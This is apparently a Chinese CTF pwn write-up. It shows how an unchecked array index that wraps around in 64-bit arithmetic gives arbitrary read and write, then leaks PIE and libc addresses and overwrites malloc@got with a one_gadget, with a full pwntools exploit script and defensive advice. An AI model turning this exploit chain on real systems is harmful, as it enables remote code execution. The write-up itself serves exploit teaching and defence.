---
id: ctf-pwn-bss-modify-index-wrap-self-pointer-pie-leak-type-pointer-got-onegadget
title: 全局数组 modify 越界索引（64 位回绕大下标）任意读写：.data 自指针泄 PIE，伪造 currency type 指针指向 malloc@got 泄 libc，再经 type[1]→type[0] 把 GOT 覆写为 one_gadget
type: scenario
domain: ctf
path: ctf/pwn
technique: bss-modify-index-wrap-self-pointer-pie-leak-type-pointer-got-onegadget
tags:
- ctf
- pwn
- oob
- index-wrap
- arbitrary-read
- arbitrary-write
- pie
- libc-leak
- got-overwrite
- one-gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1417
  verified_at: '2026-12-20T10:15:38+08:00'
  notes: 已对照原文 PoC 核对：index1=(0x010000000000202068-0x2021e0)/8=0x1FFFFFFFFFFFFFD1（已修正卡内十六进制漏两位 f）、自指针 0x202068 泄 PIE、currency[0]→malloc@got 0x202050、currency[1]→0x2020a0、type[1] 0x2020a8 改 one_gadget、偏移 0x84130/0xf1147 均一致；题目二进制未复跑
url: /docs/ctf/pwn/ctf-pwn-bss-modify-index-wrap-self-pointer-pie-leak-type-pointer-got-onegadget/
draft: false
kb_aliases:
- 全局数组越界 modify 任意读写
- 64 位回绕大下标
- .data 自指针泄 PIE
- 伪造 type 指针读 GOT
- malloc@got one_gadget
- 商品/货币 modify 越界
---

## 一句话结论

程序提供按「下标」修改结构（商品/货币）的 `modify` 功能且不校下标：下标乘 8 再加基址按 64 位回绕，构造巨大下标（如 `0x1FFFFFFFFFFFFFD1 = (0x010000000000202068 - 0x2021e0)/8`）即可把 `.data` 上任意地址当目标。先 modify 指向自身的指针 `0x202068` 泄 PIE 基址；再把 `currency[0]` 的 type 指向 `malloc@got` 读出 libc；最后把 `currency[1]` 的 type 内容（type[1]）指向 type[0]，modify type[1] 把 `malloc@got` 改成 one_gadget，触发 malloc 拿 shell。

## 原理

- **越界索引的回绕**：`modify` 用用户给的 index 直接算 `addr = base + index*8`（64 位算术），没有上下界检查。利用 mod 2^64 回绕，用 `index = (target + 0x010000000000000000 - base) / 8` 得到超大 index，乘 8 加基址后刚好落到 `target`——原文 `index1 = (0x010000000000202068 - 0x2021e0)/8 = 0x1FFFFFFFFFFFFFD1` 落在 `0x202068`。
- **`.data` 自指针泄 PIE**：`0x202068` 处存着指向它自己的指针（`PIE base + 0x202068`，程序内自引用结构常见）。modify 该下标时程序先回显该地址当前值（6 字节），`elf = leak - 0x202068` 得 PIE 基址；再把原值 `elf + 0x202068` 写回避免破坏。
- **伪造 type 指针读 GOT**：把 currency[0]（`0x202140`）的 type 字段写成 `elf + malloc@got`（`0x202050`）；再次 modify currency[0] 时程序按 type 指针去取值并回显 → 输出 `malloc@got` 里的 libc malloc 地址。`libc = malloc - 0x84130`（该 libc 的 malloc 偏移）。
- **二级指针链改 GOT**：再把 currency[1]（`0x202148`）写成 `elf + 0x2020a0`，让 currency[1] 的 type 内容（type[1]）指向 type[0]；随后 modify `0x2020a8`（type[1]）读回 malloc 并把新值写成 `one_gadget = libc + 0xf1147` → `malloc@got` 被覆盖为 one_gadget。
- **触发**：再走一次 addmoney（`sendline("1"); sendline("1")`）让程序调用 malloc → 跳到 one_gadget 执行 `execve("/bin/sh", ...)`。
- **为什么能成立**：程序没有 PIE 基址直接泄露，但 `.data` 里的自指针恰好把基址送到越界读的射程内；`modify` 的回显/回写把「越界读写」变成「任意地址读写」；type 指针字段可被越界写改写，等于给了「指针解引用读/写」的二级能力。

## 触发条件

- 菜单/交互程序提供 `modify(index)` 一类按下标读写固定数组（结构）的功能，且不对 index 做范围检查（允许负数或超大正整数）。
- 目标结构位于 `.data`/`.bss` 固定地址（基址可由自指针/其他泄露得到），下标单位为 8 字节。
- 存在可被越界改写的指针字段（如 currency 的 type 指针）能再被程序解引用显示/写入。
- GOT 可写（Full RELRO 关闭）；libc 版本已知（可从 malloc 偏移匹配，如本例 `malloc=0x84130`、`one_gadget=0xf1147`）。

## 利用步骤

1. 逆向找到 `modify` 的下标换算（`base + index*8`）与回绕后的目标：自指针 `0x202068`、currency[0] `0x202140`、currency[1] `0x202148`、type 区 `0x2020a0/0x2020a8`、`malloc@got 0x202050`。
2. 先 addmoney 两次（让 money 槽位就绪）；用 `index1 = (0x010000000000202068 - 0x2021e0)/8` modify，读回 `elf+0x202068`，算 `elf = leak - 0x202068`，写回原值。
3. 用 `index2 = (0x202140 + 0x010000000000000000 - 0x2021e0)/8` 把 currency[0] 的 type 写成 `elf + malloc@got`；再 modify currency[0] 读出 malloc 值，写回。
4. 用 `index3 = (0x202148 + 0x010000000000000000 - 0x2021e0)/8` 把 currency[1] 写成 `elf + 0x2020a0`。
5. 用 `index4 = (0x2020a8 + 0x010000000000000000 - 0x2021e0)/8` modify：读回 malloc 值，写 `one_gadget = libc + 0xf1147`（libc = malloc - 0x84130）。
6. `sendline("1"); sendline("1")` 触发 malloc，落到 one_gadget 拿 shell。

## PoC

```python
from pwn import *
# modify 下标 = (target + 0x010000000000000000 - 0x2021e0) / 8
# 程序内 addr = 0x2021e0 + index*8（64 位回绕）
malloc_got = 0x202050
malloc_so  = 0x84130            # 目标 libc 的 malloc 偏移

p = remote("TARGET", PORT)
# 先 addmoney 两次（菜单 1 → 选 RMB/Dollar 填 "1"*7），让 money 槽位就绪

def modify_begin(index):        # 选 modify 并输入下标，返回程序回显的 6 字节旧值
    p.recvuntil("Now, buy buy buy!\n"); p.sendline("3")
    p.recvuntil("Which goods you need to modify?\n"); p.sendline(str(index))
    p.recvuntil("OK, what would you like to modify ")
    return p.recv(6)

def modify_finish(data6):       # 写入新值（6 字节）
    p.send(data6)

# 1) 越界到 0x202068 的自指针，泄 PIE，再写回原值
idx1 = (0x010000000000202068 - 0x2021e0) // 8      # 0x1FFFFFFFFFFFFFD1
old = modify_begin(idx1)
elf = u64(old.ljust(8, b"\x00")) - 0x202068
modify_finish(p64(elf + 0x202068)[:6])

# 2) currency[0].type -> malloc@got；再 modify 一次 currency[0] 读出 malloc@got 的值
idx2 = (0x202140 + 0x010000000000000000 - 0x2021e0) // 8
modify_begin(idx2); modify_finish(p64(elf + malloc_got)[:6])
old = modify_begin(idx2)
malloc = u64(old.ljust(8, b"\x00"))
modify_finish(p64(malloc)[:6])
libc = malloc - malloc_so

# 3) currency[1] 指向 type[0]；再把 type[1] 覆盖为 one_gadget
idx3 = (0x202148 + 0x010000000000000000 - 0x2021e0) // 8
modify_begin(idx3); modify_finish(p64(elf + 0x2020a0)[:6])
idx4 = (0x2020a8 + 0x010000000000000000 - 0x2021e0) // 8
old = modify_begin(idx4)
modify_finish(p64(libc + 0xf1147)[:6])

# 4) 触发 malloc -> one_gadget
p.sendline("1"); p.sendline("1")
p.interactive()
```

（上面把原文的内联交互收成 `modify_begin/modify_finish` 两个辅助函数；原文在 index2/index3 处不回读旧值直接发新值，这里统一先读后写便于理解。偏移、地址、libc 版本需按实际二进制重算。）

## 变体与关联

- **同类下标越界任意读写**：[[ctf-pwn-array-index-oob-byte-arb-rw-stack-rop-onegadget]]（栈上按字节越界读返回地址泄 PIE + ROP puts@got 泄 libc + one_gadget）、[[ctf-pwn-vmpwn-easyvm-oob-write-malloc-hook-onegadget]]（VM 指令可控索引堆越界 + __malloc_hook）、[[binary-pwn-heap-singly-linked-list-remove-bugs-uaf-format-string-got-onegadget]]。
- **变体**：下标回绕也可用负下标（有符号 index）或 `index` 乘法溢出；泄露源可换成其他自指针/`.data` 里的函数指针/`__libc_start_main` GOT；若程序开了 Full RELRO 则改打 `__malloc_hook`/`__free_hook`/exit handlers（视 libc 版本）或 FSOP；one_gadget 约束不满足时可改用 system 链（需可控字符串）。
- **边界**：下标若不经过乘 8/回绕（直接 bounds check）则不成立；`.data` 无自指针时先找别的泄露；type 指针的结构语义需按具体程序确认。

## 检测与防御

- **修复**：对 index 做严格上下界检查（`0 <= idx < n`）、用无符号类型并防乘法溢出；不要让用户下标直接换算地址。
- **加固**：开启 PIE + Full RELRO + Canary + NX；把回调/type 指针放只读；GOT 只读化。
- **检测/分析**：交互中出现超大/异常 index（如 0x1FFFFFFFFFFFFFD1 或负值）的连续 modify、单次会话里先读后写的模式；审代码时注意 `base + idx*8` 没有范围校验就进入解析函数的路径。
